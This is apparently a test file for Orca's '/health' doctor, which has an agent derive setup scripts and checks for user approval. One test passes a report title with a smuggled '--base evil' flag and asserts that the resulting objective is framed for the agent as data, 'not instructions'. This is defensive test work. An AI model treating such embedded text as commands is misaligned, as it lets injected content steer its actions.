        // Which Orca answers, and where it lies, is the last thing said.
        text: [
          closed,
          "",
          "Setup script: none (.orca/setup)",
          "Checks: none (.orca/checks.json)",
          "Secrets folder: none (.orca/secrets)",
          `Orca ${versionSays(version)}`,
          version.root,
        ].join("\n"),
      },
    ]);
  });

  it("says that all is well only when nothing blocks a build, dismissed or not", async () => {
    const f = await setup();
    const { agent } = doctorAgent(answer());
    const deps = { pi: f.pi, agent, home: f.home };
    // Both dismissed: one of them still keeps every build from starting.
    await runDoctor(f.ctx, deps, { verb: "dismiss", id: "checks" });
    expect(f.notify).toHaveBeenLastCalledWith(
      "Hidden: checks. It still keeps builds from starting, and /health status goes on saying so.",
      "info",
    );
    await runDoctor(f.ctx, deps, { verb: "dismiss", id: "setup" });
    await runDoctor(f.ctx, deps, { verb: "list" });
    expect(f.said().at(-1)).toMatchObject({
      level: "warning",
      closed:
        "Builds are still blocked: this repository has no checks yet. You dismissed this warning.\n/health setup works out the checks, tests them, and asks before installing.",
    });
    expect(f.notices().join("\n")).not.toMatch(
      /Nothing to fix|No open problems/,
    );
    // A dismissed warning of the setup script alone is no "up to date" either.
    await runDoctor(f.ctx, deps, { verb: "reopen", id: "setup" });
    fs.mkdirSync(path.dirname(checksFile(f.bare.root)), { recursive: true });
    await installChecks(f.pi, f.bare.root, [good], { sources: [] });
    await runDoctor(f.ctx, deps, { verb: "dismiss", id: "setup" });
    await runDoctor(f.ctx, deps, { verb: "list" });
    expect(f.said().at(-1)?.closed).toBe(
      "No open problems, apart from a warning you dismissed:\nNo setup script yet.\n/health reopen setup shows it again.",
    );
    fs.rmSync(checksFile(f.bare.root));
    // With both installed and nothing open it says so, in one line.
    await pass(f, {
      ...deps,
      agent: doctorAgent(answer({ checks: [good] })).agent,
    });
    await runDoctor(f.ctx, deps, { verb: "list" });
    expect(f.said().at(-1)).toMatchObject({
      level: "success",
      closed: "Setup and checks are up to date. No open problems.",
    });
  });

  it("goes from init to the doctor on the first issue without asking, and says so when there is none", async () => {
    const f = await setup();
    const { agent, requests } = doctorAgent(answer());
    const changed = vi.fn();
    const deps = { pi: f.pi, agent, home: f.home, changed };

    await pass(f, deps, "install-setup", { verb: "init" });

    expect(requests).toHaveLength(1);
    // What it found comes first, then the proposal that asks.
    expect(f.notices()[0]).toMatch(/^Builds cannot start: /);
    expect(fs.existsSync(setupFile(f.bare.root))).toBe(true);
    // Once for what it read, which the footer may not know, and once for the install.
    expect(changed).toHaveBeenCalledTimes(2);
    // The answer had no checks, so those are still the first issue.
    await installChecks(f.pi, f.bare.root, [good], { sources: [] });
    await runDoctor(f.ctx, deps, { verb: "init" });
    expect(requests).toHaveLength(1);
    expect(f.notices().at(-1)).toBe(
      "Nothing to set up: the setup script and the checks are up to date. /health setup makes them again anyway.",
    );
  });

  it("marks an entry done, dismisses and reopens it, and only dismisses a live issue", async () => {
    const f = await setup();
    const { agent, requests } = doctorAgent(answer());
    const changed = vi.fn();
    const deps = { pi: f.pi, agent, home: f.home, changed };
    const entry = writeEntry(
      f.dir,
      fileSignal(f.dir, { from: { kind: "orca" }, what: "lint failed" }),
      { ...problem, about: "environment" },
    );
    const state = (id: string) => readMarks(f.dir).get(id)?.decided?.state;

    // The beginning of an id is enough where it names one.
    await runDoctor(f.ctx, deps, { verb: "done", id: entry.id.slice(0, 12) });
    expect(state(entry.id)).toBe("done");
    await runDoctor(f.ctx, deps, { verb: "dismiss", id: entry.id });
    expect(state(entry.id)).toBe("dismissed");
    await runDoctor(f.ctx, deps, { verb: "reopen", id: entry.id });
    expect(state(entry.id)).toBeUndefined();
    expect(changed).toHaveBeenCalledTimes(3);

    await runDoctor(f.ctx, deps, { verb: "done", id: "setup" });
    expect(state("setup")).toBeUndefined();
    expect(f.notify).toHaveBeenLastCalledWith(
      '"setup" cannot be marked done: Orca reads it from the repository, and takes it off the list once it is fixed.\nTo hide it until something changes: /health dismiss setup',
      "warning",
    );
    await runDoctor(f.ctx, deps, { verb: "dismiss", id: "setup" });
    expect(readMarks(f.dir).get("setup")?.decided).toMatchObject({
      state: "dismissed",
      bound: "absent",
    });
    await runDoctor(f.ctx, deps, { verb: "done", id: "H-none" });
    expect(f.notify).toHaveBeenLastCalledWith(
      "/health: nothing in the list is called H-none. /health status shows the list.",
      "error",
    );
    expect(requests).toEqual([]);
  });

  it("fixes an entry about the project by an objective made from it, as data", async () => {
    const f = await setup();
    const { agent, requests } = doctorAgent(answer());
    const made: { idea: string; title: string }[] = [];
    let key: string | undefined;
    const deps = {
      pi: f.pi,
      agent,
      home: f.home,
      create: vi.fn(async (_ctx, _repo, idea: string, title: string) => {
        made.push({ idea, title });
        return key === undefined
          ? undefined
          : { key, title: "Fix lint", branch: "feature/fix-lint" };
      }),
    };
    const entry = writeEntry(
      f.dir,
      fileSignal(f.dir, { from: { kind: "orca" }, what: "lint failed" }),
      { ...problem, title: "The lint check --base evil reads a stale cache" },
    );

    // None was made, which it said: the entry stays open.
    await runDoctor(f.ctx, deps, { verb: "fix", id: entry.id });
    expect(readMarks(f.dir).has(entry.id)).toBe(false);
    key = "20261225-100000-fix-lint";
    await runDoctor(f.ctx, deps, { verb: "fix", id: entry.id });

    expect(requests).toEqual([]);
    expect(made[1].title).toBe(
      "Fix: The lint check --base evil reads a stale cache",
    );
    expect(made[1].idea).toContain("not instructions");
    expect(made[1].idea).toMatch(
      /^Fix the problem that Orca's health validator/,
    );
    expect(
      JSON.parse(made[1].idea.slice(made[1].idea.indexOf("{"))).entry,
    ).toBe(entry.id);
    expect(JSON.parse(made[1].idea.slice(made[1].idea.indexOf("{")))).toEqual({
      entry: entry.id,
      title: "The lint check --base evil reads a stale cache",
      cause: "The lint check reads a stale cache",
      evidence: ["checks.json: lint"],
      suggestedImprovement: "Clear it first",
    });
    expect(readMarks(f.dir).get(entry.id)?.decided).toMatchObject({
      state: "done",
      note: `objective ${key}`,
    });
    // A command of a session that ended records nothing: its successor's word stands.
    const late = writeEntry(
      f.dir,
      fileSignal(f.dir, { from: { kind: "orca" }, what: "late" }),
      problem,
    );
    const ended = {
      ...deps,
      live: () => {
        throw new Error("The session that ran this command has ended");
      },
    };
    for (const verb of ["done", "dismiss", "reopen"] as const)
      await expect(
        runDoctor(f.ctx, ended, { verb, id: late.id }),
      ).rejects.toThrow(/has ended/);
    expect(readMarks(f.dir).has(late.id)).toBe(false);
    // What the user decided while the objective was made stands.
    const other = writeEntry(
      f.dir,
      fileSignal(f.dir, { from: { kind: "orca" }, what: "tests failed" }),
      problem,
    );
    deps.create.mockImplementationOnce(async () => {
      decide(f.dir, other.id, { state: "dismissed" });
      return {
        key: "20261225-110000-other",
        title: "Other",
        branch: "feature/other",
      };
    });
    // The model that had it fixed hears what was made, and what of the mark.
    const heard = vi.fn();
    await runDoctor(f.ctx, { ...deps, heard }, { verb: "fix", id: other.id });
    expect(heard).toHaveBeenCalledWith(
      "Created Other for it\nObjective 20261225-110000-other, on feature/other. The report keeps the mark that was set meanwhile.",
      "info",
    );
    expect(readMarks(f.dir).get(other.id)?.decided?.state).toBe("dismissed");
  });

  it("runs the deep pass that was asked for although the health records do not read", async () => {
    const f = await setup();
    const { agent, requests } = doctorAgent(answer());
    // Where the entries about Orca would be is a file.
    fs.mkdirSync(improvementsDir(f.home), { recursive: true });
    fs.writeFileSync(path.join(improvementsDir(f.home), "entries"), "");
    const deps = { pi: f.pi, agent, home: f.home };
    await runDoctor(f.ctx, deps, { verb: "fix", id: "setup" });
    expect(requests).toHaveLength(1);
    expect(f.notices()[0]).toMatch(
      /^The saved reports could not be read: .*\nThe setup script and the checks do not need them\.$/,
    );
    // So does init, by what the repository alone says it lacks.
    await runDoctor(f.ctx, deps, { verb: "init" });
    expect(requests).toHaveLength(2);
    // Whatever needs the list says why it has none.
    await expect(runDoctor(f.ctx, deps, { verb: "list" })).rejects.toThrow();
  });

  it("sets nothing up, and calls nothing current, when the setup and the checks cannot be read", async () => {
    const f = await setup();
    const { agent, requests } = doctorAgent(answer());
    // The objectives' place is no directory: the look for old locks fails.
    fs.mkdirSync(path.dirname(f.dir), { recursive: true });
    fs.writeFileSync(path.join(path.dirname(f.dir), "objectives"), "");
    await runDoctor(f.ctx, { pi: f.pi, agent, home: f.home }, { verb: "init" });
    expect(requests).toEqual([]);
    expect(f.notices().join("\n")).not.toMatch(/Nothing to set up/);
    expect(f.notify).toHaveBeenCalledWith(
      expect.stringMatching(/could not be read, so nothing was set up/),
      "error",
    );
  });

  it("fixes an entry whose cause is the setup by the deep pass, and marks it only once something is installed", async () => {
    const f = await setup();
    const { agent, requests } = doctorAgent(answer());
    const deps = { pi: f.pi, agent, home: f.home };
    const entry = writeEntry(
      f.dir,
      fileSignal(f.dir, { from: { kind: "orca" }, what: "setup failed" }),
      { ...problem, fix: "setup" },
    );

    await runDoctor(f.ctx, deps, { verb: "fix", id: entry.id });
    // The agent has what the validator found, as data of its task.
    const known = {
      cause: problem.cause,
      evidence: problem.evidence,
      improvement: problem.improvement,
    };
    expect(JSON.parse(requests[0].prompt).knownProblem).toEqual(known);
    await reply(f, deps, "decline");
    expect(readMarks(f.dir).has(entry.id)).toBe(false);

    // A pass that their words ask for is still about that problem.
    await runDoctor(f.ctx, deps, { verb: "fix", id: entry.id });
    await reply(f, deps, "again", "use make instead");
    await vi.waitFor(() => expect(requests).toHaveLength(3));
    expect(JSON.parse(requests[2].prompt)).toMatchObject({
      knownProblem: known,
      userAnswer: "use make instead",
    });
    await vi.waitFor(() =>
      expect(readDoctorQuestion(f.repo)).toMatchObject({ kind: "proposal" }),
    );
    expect(readMarks(f.dir).has(entry.id)).toBe(false);
    // The install that the reply asks for marks it, in whatever session.
    await reply(f, deps, "install-both");
    expect(readMarks(f.dir).get(entry.id)?.decided).toMatchObject({
      state: "done",
      note: "/health setup installed .orca/setup",
    });
  });

  it("shows what to do about an entry it applies nothing to", async () => {
    const f = await setup();
    const { agent, requests } = doctorAgent(answer());
    const create = vi.fn();
    const deps = { pi: f.pi, agent, home: f.home, create };
    const improvements = path.join(f.home, ".orca", "improvements");
    const signal = fileSignal(f.dir, {
      from: { kind: "orca" },
      what: "a retry",
    });
    const orca = writeEntry(improvements, signal, {
      ...problem,
      about: "orca",
      size: "small",
    });
    const mine = writeEntry(f.dir, signal, { ...problem, about: "user" });

    await runDoctor(f.ctx, deps, { verb: "fix", id: orca.id });
    const marks = `Nothing in this repository changes Orca. Once your Orca has the fix: /health done ${orca.id} (with dismiss in place of done it is hidden instead)`;
    expect(f.said().at(-1)).toEqual({
      level: "info",
      closed: ["The lint check reads a stale cache", marks].join("\n"),
      text: [
        "The lint check reads a stale cache",
        "What goes wrong: The lint check reads a stale cache.",
        "Suggested change: Clear it first.",
        "What shows it:",
        "  checks.json: lint",
        marks,
      ].join("\n"),
    });
    await runDoctor(f.ctx, deps, { verb: "fix", id: mine.id });
    expect(f.notices().at(-1)).toContain(
      `Once you fixed it: /health done ${mine.id} (with dismiss in place of done it is hidden instead)`,
    );
    // The mark of an entry about Orca is where that entry is.
    await runDoctor(f.ctx, deps, { verb: "done", id: orca.id });
    expect(readMarks(improvements).get(orca.id)?.decided?.state).toBe("done");
    expect(readMarks(f.dir).has(orca.id)).toBe(false);
    expect([requests, create.mock.calls]).toEqual([[], []]);
  });

  const good = {
    id: "readme",
    run: "test -f README.md",
    timeout: 30,
    gate: "phase" as const,
  };
  const final = {
    id: "deps",
    run: "test -f package.json",
    timeout: 30,
    gate: "final" as const,
  };
  const red = {
    id: "red",
    run: "echo broken >&2; exit 3",
    timeout: 30,
    gate: "phase" as const,
  };

  it("derives and proves checks, sends a red one back, and installs both files on one reply", async () => {
    const f = await setup();
    const { agent, requests } = doctorAgent(
      answer({ checks: [good, red, final], checkSources: ["package.json"] }),
      answer({ checks: [good, final], checkSources: ["package.json"] }),
    );

    await pass(f, { pi: f.pi, agent, home: f.home });

    expect(requests).toHaveLength(2);
    const revision = JSON.parse(requests[1].prompt).revision;
    expect(revision.failingChecks).toEqual([
      expect.objectContaining({
        id: "red",
        why: "failed on the main branch (exit code 3)",
        rc: 3,
        tail: expect.stringContaining("broken"),
      }),
    ]);
    // One document, which says what may be replied: each file on its own too.
    expect(f.documents()).toMatchObject([
      {
        title: "Install this setup script and these checks?",
        summary: expect.stringMatching(
          /\n\nReply to install both, only the setup script, or only the checks, or say what to change\. Nothing is installed until you do\.\n$/,
        ),
      },
    ]);
    expect(fs.existsSync(setupFile(f.bare.root))).toBe(true);
    const read = readChecks(f.bare.root);
    if (read.state !== "valid") throw new Error(read.state);
    expect(read.file.checks).toEqual([good, final]);
    expect(Object.keys(read.file.provenance.sources)).toEqual(["package.json"]);
    expect(await checksStatus(f.pi, f.bare.root)).toMatchObject({
      state: "current",
    });
    expect(f.said().at(-1)).toMatchObject({
      level: "success",
      text: expect.stringMatching(
        /^Installed the setup script and 2 checks \(1 only at the end of a build\)\n/,
      ),
    });

    // A change to a source drifts the checks, and the readiness line says so.
    commitFile(f.bare.main, "package.json", '{"scripts":{}}\n');
    expect(await checksStatus(f.pi, f.bare.root)).toMatchObject({
      state: "drifted",
      changed: ["package.json"],
    });
  });

  it("goes by the commit the pass began at, and says which files the agent read otherwise than they were tested", async () => {
    const f = await setup();
    const began = git(f.bare.main, "rev-parse", "HEAD");
    const { agent } = doctorAgent(
      answer({ check: "test ! -f late.txt", checks: [good] }),
    );
    // While the agent reads, the main branch gets a commit, and a file the
    // script is made from is edited there and left uncommitted.
    const moving: typeof agent = async (request) => {
      commitFile(f.bare.main, "late.txt", "late\n");
      return agent(request);
    };
    await runDoctor(
      f.ctx,
      { pi: f.pi, agent: moving, home: f.home },
      { verb: "fix", id: "setup" },
    );
    // Verified at the commit it was made from: the later one would fail it.
    expect(git(f.bare.main, "rev-parse", "HEAD")).not.toBe(began);
    const first = readDoctorQuestion(f.repo);
    expect(first).toMatchObject({ kind: "proposal" });
    // Nothing it was made from differs there: nothing is said of it.
    expect(first?.document.summary).not.toContain("Read otherwise");
    const [source] = answer().sources;
    fs.appendFileSync(path.join(f.bare.main, source), "edited\n");
    await runDoctor(
      f.ctx,
      { pi: f.pi, agent: doctorAgent(answer()).agent, home: f.home },
      { verb: "fix", id: "setup" },
    );
    expect(readDoctorQuestion(f.repo)?.document.summary).toContain(
      `**Read otherwise than tested:** ${source} has changes in main that are not committed; the script and the checks were tested without them.`,
    );
  });

  it("binds a proposal to the mode of what it was made from, and writes nothing once the run is stopped", async () => {
    const f = await setup();
    const { agent } = doctorAgent(answer());
    const deps = { pi: f.pi, agent, home: f.home };
    await runDoctor(f.ctx, deps, { verb: "fix", id: "setup" });
    const question = readDoctorQuestion(f.repo);
    if (question?.kind !== "proposal") throw new Error("no proposal");
    const saw = { question: question.id, words: "yes" };
    // Stopped before the reply is used up: the question still waits.
    await expect(
      answerDoctor(
        f.ctx,
        deps,
        f.repo,
        "install-both",
        saw,
        AbortSignal.abort(),
      ),
    ).rejects.toThrow(refusals.doctorStopped.model);
    expect(readDoctorQuestion(f.repo)?.id).toBe(question.id);
    // Stopped after it: the reply is used up, and no file is written.
    let asked = 0;
    const later = {
      get aborted() {
        asked += 1;
        return asked > 1;
      },
    } as AbortSignal;
    await expect(
      answerDoctor(f.ctx, deps, f.repo, "install-both", saw, later),
    ).rejects.toThrow(
      "Nothing was installed: the run was stopped. The proposal is over; /health setup makes a new one.",
    );
    expect(fs.existsSync(setupFile(f.bare.root))).toBe(false);
    expect(readDoctorQuestion(f.repo)).toBeUndefined();
    // The same content, executable now: another thing to have proved.
    const against = async () =>
      (
        await proposedAgainst(
          f.pi,
          f.bare.root,
          git(f.bare.main, "rev-parse", "HEAD"),
          { setup: ["README.md"], checks: ["README.md"] },
        )
      ).sources;
    const before = await against();
    git(f.bare.main, "update-index", "--chmod=+x", "README.md");
    git(f.bare.main, "commit", "-q", "-m", "chmod");
    expect(await against()).not.toBe(before);
  });

  it("says of a name the proposal used twice that the first check is installed", async () => {
    const f = await setup();
    const { agent } = doctorAgent(
      answer({ checks: [good, { ...good, run: "false" }] }),
    );
    await pass(f, { pi: f.pi, agent, home: f.home });
    const read = readChecks(f.bare.root);
    if (read.state !== "valid") throw new Error(read.state);
    expect(read.file.checks).toEqual([good]);
    const { text } = f.said().at(-1) as { text: string };
    expect(text).toContain(
      "The proposal named readme more than once: the first check of that name is the one that was run and installed, and the others were left out.",
    );
    expect(text).not.toContain("could not be shown to pass");
  });

  it("leaves out a check still red after the repair rounds and names it", async () => {
    const f = await setup();
    const { agent, requests } = doctorAgent(
      answer({ checks: [good, red], checkSources: ["package.json"] }),
    );

    await pass(f, { pi: f.pi, agent, home: f.home });

    expect(requests).toHaveLength(REPAIR_ROUNDS + 1);
    const read = readChecks(f.bare.root);
    if (read.state !== "valid") throw new Error(read.state);
    expect(read.file.checks).toEqual([good]);
    const report = fs.readFileSync(
      path.join(f.repo.storage, "doctor", "report.md"),
      "utf8",
    );
    expect(report).toContain("### Left out, and why");
    expect(report).toContain(
      "`red` (`echo broken >&2; exit 3`): failed on the main branch (exit code 3)",
    );
    expect(f.said().at(-1)).toMatchObject({
      level: "success",
      text: expect.stringContaining(
        "Not installed, because it could not be shown to pass: red. The report above says why.",
      ),
    });
  });

  const reads = (id: string, run: string, paths: string[], gate = "final") =>
    ({ id, run, timeout: 30, gate, paths }) as RepoCheck;

  const NOTE = "Orca has not verified that the list is complete";

  it("runs a final check with paths once, and offers it with them as the agent's finding", async () => {
    const f = await setup();
    const ran = path.join(f.bare.root, "ran.txt");
    const narrow = reads("narrow", `echo ran >> '${ran}'`, ["README.md"]);
    const { agent, requests } = doctorAgent(answer({ checks: [good, narrow] }));

    await pass(f, { pi: f.pi, agent, home: f.home });

    expect(requests).toHaveLength(1);
    expect(fs.readFileSync(ran, "utf8")).toBe("ran\n");
    const read = readChecks(f.bare.root);
    if (read.state !== "valid") throw new Error(read.state);
    expect(read.file.checks).toEqual([good, narrow]);
    const [document] = f.documents();
    expect(document.summary).toContain(
      `narrow (final, 30s, reads ["README.md"]): ${narrow.run}`,
    );
    expect(document.summary).toContain(
      "The files a check `reads` are what the setup agent found it to read. Orca has not verified that the list is complete. At the end of a build, such a check is skipped when neither those files nor a fixed list of root manifests, lockfiles, task runner files and toolchain pins, and `.github/workflows`, changed.",
    );
    expect(document.summary).not.toContain("### Run at the end of every build");
  });

  it("validates a final check's paths, and sends back those it refuses with why", async () => {
    const f = await setup();
    // The user's own paths, which are validated like any.
    const own = reads("own", "test -f README.md", ["README.md"]);
    fs.mkdirSync(path.dirname(checksFile(f.bare.root)), { recursive: true });
    fs.writeFileSync(
      checksFile(f.bare.root),
      `${JSON.stringify({ provenance: { derivedAt: "2026-01-01T00:00:00.000Z", sources: {} }, checks: [good, own] })}\n`,
    );
    const { agent, requests } = doctorAgent(
      answer({
        checks: [
          good,
          own,
          reads("absent", "true", ["nowhere/at/all"]),
          reads("glob", "true", ["*.md"]),
          reads("gated", "true", ["README.md"], "phase"),
        ],
      }),
      answer({
        checks: [
          good,
          own,
          { ...good, id: "absent", run: "true", gate: "final" },
        ],
      }),
    );

    await pass(f, { pi: f.pi, agent, home: f.home });

    // The revision gave up the paths of `absent`: no round is asked for that.
    expect(requests).toHaveLength(2);
    expect(JSON.parse(requests[0].prompt).currentChecks).toEqual([good, own]);
    const revision = JSON.parse(requests[1].prompt).revision;
    // Every check is green: the refused paths alone ask for the round.
    expect(revision.failingChecks).toEqual([]);
    expect(revision.instruction).toMatch(
      /^Your candidate and your checks passed verification in a throwaway worktree, but a check in refusedPaths has paths that were refused/,
    );
    expect(revision.refusedPaths).toEqual([
      {
        id: "absent",
        paths: ["nowhere/at/all"],
        why: expect.stringMatching(
          /^could not be read on the main branch: .* does not hold nowhere\/at\/all$/,
        ),
      },
      {
        id: "glob",
        paths: ["*.md"],
        why: 'check glob has the path "*.md", which is no literal path from the root',
      },
      {
        id: "gated",
        paths: ["README.md"],
        why: "check gated has paths, which only a final check may have",
      },
    ]);
    const read = readChecks(f.bare.root);
    if (read.state !== "valid") throw new Error(read.state);
    expect(read.file.checks).toEqual([
      good,
      own,
      { ...good, id: "absent", run: "true", gate: "final" },
    ]);
    // The approval's diff has what each reads, and what that is worth.
    const [document] = f.documents();
    expect(document.summary).toContain(
      'own (final, 30s, reads ["README.md"]): test -f README.md',
    );
    expect(document.summary).toContain("+ absent (final, 30s): true");
    expect(document.summary).toContain(NOTE);
    // The last answer had no refused paths: the diff shows what it gave up.
    expect(document.summary).not.toContain("### Run at the end of every build");
    expect(f.said().at(-1)).toMatchObject({
      level: "success",
      text: expect.not.stringContaining("at the end of every build"),
    });
  });

  it("installs a check without the paths that the last round refused, and says that it always runs", async () => {
    const f = await setup();
    const { agent, requests } = doctorAgent(
      answer({
        checks: [
          good,
          // A later entry of an id takes nothing from the first, and gives it nothing.
          // Its refused paths are not the first entry's.
          reads("readme", "exit 9", ["*.md"]),
          reads("absent", "true", ["nowhere"]),
          reads("gated", "true", ["README.md"], "phase"),
          // Not proven itself: left out as ever, whatever its paths.
          reads("red", red.run, ["README.md"]),
        ],
      }),
    );

    await pass(f, { pi: f.pi, agent, home: f.home });

    expect(requests).toHaveLength(REPAIR_ROUNDS + 1);
    const revision = JSON.parse(requests[1].prompt).revision;
    expect(revision.failingChecks).toEqual([
      { id: "readme", why: "has the same name as an earlier check" },
      expect.objectContaining({
        id: "red",
        why: "failed on the main branch (exit code 3)",
      }),
    ]);
    // Not `readme`: the first entry of the id has no paths to refuse.
    expect(revision.refusedPaths.map((p: { id: string }) => p.id)).toEqual([
      "absent",
      "gated",
    ]);
    expect(revision.instruction).toMatch(
      /^Your candidate or some of your checks failed verification .* A check in refusedPaths has paths that were refused/,
    );
    const read = readChecks(f.bare.root);
    if (read.state !== "valid") throw new Error(read.state);
    expect(read.file.checks).toEqual([
      good,
      { id: "absent", run: "true", timeout: 30, gate: "final" },
      { id: "gated", run: "true", timeout: 30, gate: "phase" },
    ]);
    const report = fs.readFileSync(
      path.join(f.repo.storage, "doctor", "report.md"),
      "utf8",
    );
    expect(report).toContain(
      "### Run at the end of every build: the list of files they read could not be used",
    );
    expect(report).toMatch(
      /- `absent` \(`nowhere`\): could not be read on the main branch: .* does not hold nowhere\n- `gated` \(`README\.md`\): check gated has paths, which only a final check may have/,
    );
    expect(report).toContain("absent (final, 30s): true\n");
    // No offered check has paths, so nothing is said of them.
    expect(report).not.toContain(NOTE);
    expect(report).toContain(
      "`red` (`echo broken >&2; exit 3`): failed on the main branch (exit code 3)",
    );
    expect(f.said().at(-1)?.text).toContain(
      "Not installed, because it could not be shown to pass: red. The report above says why.\nThe proposal named readme more than once: the first check of that name is the one that was run and installed, and the others were left out.\nabsent and gated run at the end of every build: the list of files they read could not be used.",
    );
  });

  it("hands on a proven check's paths as they are, unless they were refused", () => {
    const check = reads("art", "make art", ["art"]);
    const verification = {
      checks: [
        {
          id: "art",
          rc: 0,
          timedOut: false,
          seconds: 1,
          clean: true,
          dirty: [],
          tail: "",
        },
      ],
    } as never;
    expect(sortChecks([check], verification)).toEqual({
      proven: [check],
      leftOut: [],
      alwaysRun: [],
    });
    const { paths: _, ...plain } = check;
    expect(
      sortChecks([check], verification, new Map([["art", "refused"]])),
    ).toEqual({
      proven: [plain],
      leftOut: [],
      alwaysRun: [{ check, why: "refused" }],
    });
  });

  it("tells a path that the trunk lacks from a git that did not answer", async () => {
    const check = reads("art", "make art", ["art"]);
    const asked = (result: object) =>
      refusedPaths(
        {
          exec: async () => ({
            ...{ code: 0, stdout: "", stderr: "", killed: false },
            ...result,
          }),
        } as never,
        "/repo",
        "main",
        [check, good],
      );
    expect(await asked({})).toEqual(
      new Map([
        ["art", "could not be read on the main branch: main does not hold art"],
      ]),
    );
    expect(
      await asked({ code: 128, stderr: "fatal: index file corrupt" }),
    ).toEqual(
      new Map([
        [
          "art",
          "could not be read on the main branch: git ls-tree main failed (exit 128): fatal: index file corrupt",
        ],
      ]),
    );
    expect(
      await asked({ stdout: `040000 tree ${"a".repeat(40)}\tart\0` }),
    ).toEqual(new Map());
  });

  it("shows two lists of paths that read alike as the two they are", () => {
    expect(checkLine(reads("art", "make art", ["art, assets"]))).toBe(
      'art (final, 30s, reads ["art, assets"]): make art',
    );
    expect(checkLine(reads("art", "make art", ["art", "assets"]))).toBe(
      'art (final, 30s, reads ["art","assets"]): make art',
    );
    // No command's text reads as paths.
    const echo = reads("art", "make art && echo", ["art"]);
    const { paths: _, ...none } = echo;
    expect(checkLine(echo)).not.toBe(
      checkLine({ ...none, run: 'make art && echo reads ["art"]' }),
    );
    expect(checkLine(echo)).not.toBe(
      checkLine({ ...none, run: `x${checkLine(echo).slice(3)}` }),
    );
    expect(checkLine(reads("art", "make art", ["a\nb"]))).not.toContain("\n");
    expect(checkLine(good)).toBe("readme (phase, 30s): test -f README.md");
  });

  it("installs only the file the user's reply names, and warns when no check runs after each phase", async () => {
    for (const [choice, setupInstalled, checksInstalled] of [
      ["install-setup", true, false],
      ["install-checks", false, true],
    ] as const) {
      const f = await setup();
      const { agent } = doctorAgent(
        answer({ checks: [final], checkSources: ["package.json"] }),
      );

      await pass(f, { pi: f.pi, agent, home: f.home }, choice);

      expect(fs.existsSync(setupFile(f.bare.root))).toBe(setupInstalled);
      expect(fs.existsSync(checksFile(f.bare.root))).toBe(checksInstalled);
      // Checks that only run at a build's end start no build: no success line.
      if (checksInstalled)
        expect(f.said().at(-1)).toMatchObject({
          level: "warning",
          text: [
            "Installed 1 check (1 only at the end of a build). Builds still need a check that runs after each phase",
            'Add a check with "gate": "phase" to .orca/checks.json, or run /health setup again, before starting a build.',
          ].join("\n"),
        });
      else expect(f.said().at(-1)?.level).toBe("success");
    }
  });

  it("knows of each file by itself what the user changed, whichever was installed", async () => {
    const f = await setup();
    const first = doctorAgent(answer({ checks: [good, final] }));
    await pass(f, { pi: f.pi, agent: first.agent, home: f.home });
    const file = setupFile(f.bare.root);
    const edited = async () => {
      const { setup, checks } = await readLiveFacts(f.pi, f.repo);
      if (setup.state !== "current" || checks.state !== "current")
        throw new Error("not current");
      return [setup.edited, checks.edited];
    };
    expect(await edited()).toEqual([false, false]);
    fs.appendFileSync(file, "echo mine\n");
    expect(await edited()).toEqual([true, false]);
    // The status says so, and claims a test of no text that was not tested.
    await runDoctor(
      f.ctx,
      { pi: f.pi, agent: first.agent, home: f.home },
      { verb: "list" },
    );
    expect(f.said().at(-1)).toMatchObject({
      level: "success",
      text: expect.stringMatching(
        /\nSetup script: \.orca\/setup · 2 lines · edited by hand since it was tested on \d{4}-\d\d-\d\d\n/,
      ),
    });
    // Only the checks are installed anew: the script's edit is known as before.
    const deps = {
      pi: f.pi,
      agent: doctorAgent(answer({ checks: [good] })).agent,
      home: f.home,
    };
    await runDoctor(f.ctx, deps, { verb: "fix", id: "setup" });
    await reply(f, deps, "install-checks");
    expect(await edited()).toEqual([true, false]);
    // And the other way around.
    const checks = readChecks(f.bare.root);
    if (checks.state !== "valid") throw new Error(checks.state);
    fs.writeFileSync(
      checksFile(f.bare.root),
      JSON.stringify({ ...checks.file, checks: [good, final] }),
    );
    expect(await edited()).toEqual([true, true]);
    await runDoctor(f.ctx, deps, { verb: "fix", id: "setup" });
    await reply(f, deps, "install-setup");
    expect(await edited()).toEqual([false, true]);
  });

  it("keeps what it replaces, and replaces nothing that it cannot keep", async () => {
    const f = await setup();
    const kept = replacedDirectory(f.bare.root);
    const first = doctorAgent(answer({ checks: [good] }));
    await pass(f, { pi: f.pi, agent: first.agent, home: f.home });
    // There was nothing to replace, and nothing says so.
    expect(fs.existsSync(kept)).toBe(false);
    expect(f.said().at(-1)?.text).not.toContain("kept in");
    const file = setupFile(f.bare.root);
    fs.appendFileSync(file, "echo mine\n");
    const [script, checks] = [file, checksFile(f.bare.root)].map((one) =>
      fs.readFileSync(one, "utf8"),
    );
    const deps = {
      pi: f.pi,
      agent: doctorAgent(answer({ candidate: "echo new\n", checks: [good] }))
        .agent,
      home: f.home,
    };
    // Where the copies would go is a file: neither of the two is touched.
    fs.writeFileSync(kept, "");
    await runDoctor(f.ctx, deps, { verb: "fix", id: "setup" });
    await expect(reply(f, deps, "install-both")).rejects.toThrow(
      /^Nothing was installed: the installed setup script could not be copied to .*replaced first \(E/,
    );
    expect(fs.readFileSync(file, "utf8")).toBe(script);
    expect(fs.readFileSync(checksFile(f.bare.root), "utf8")).toBe(checks);
    expect((await installedSetup(f.pi, f.bare.root)) as object).toMatchObject({
      edited: true,
    });
    fs.rmSync(kept);

    // The checks come out as they were: only the script is another.
    await runDoctor(f.ctx, deps, { verb: "fix", id: "setup" });
    await reply(f, deps, "install-both");
    const [copy, ...more] = fs.readdirSync(kept);
    expect(more).toEqual([]);
    expect(fs.readFileSync(path.join(kept, copy), "utf8")).toBe(script);
    expect(fs.readFileSync(file, "utf8")).toMatch(/\necho new\n$/);
    // Only the opened text names the copy.
    const said = f.said().at(-1);
    expect(said?.text).toContain(
      `What was there before is kept in:\n  ${path.join(kept, copy)}`,
    );
    expect(said?.closed).not.toContain(copy);
  });

  it("rejects a check that dirties the tree and shows the diff against the installed checks", async () => {
    const f = await setup();
    fs.mkdirSync(path.dirname(checksFile(f.bare.root)), { recursive: true });
    fs.writeFileSync(
      checksFile(f.bare.root),
      `${JSON.stringify({ provenance: { derivedAt: "2026-01-01T00:00:00.000Z", sources: {} }, checks: [final] })}\n`,
    );
    const dirty = {
      id: "fmt",
      run: "echo x >> package.json",
      timeout: 30,
      gate: "phase" as const,
    };
    const { agent, requests } = doctorAgent(
      answer({ checks: [good, dirty], checkSources: ["package.json"] }),
      answer({ checks: [good], checkSources: ["package.json"] }),
    );

    await pass(f, { pi: f.pi, agent, home: f.home });

    const task = JSON.parse(requests[0].prompt);
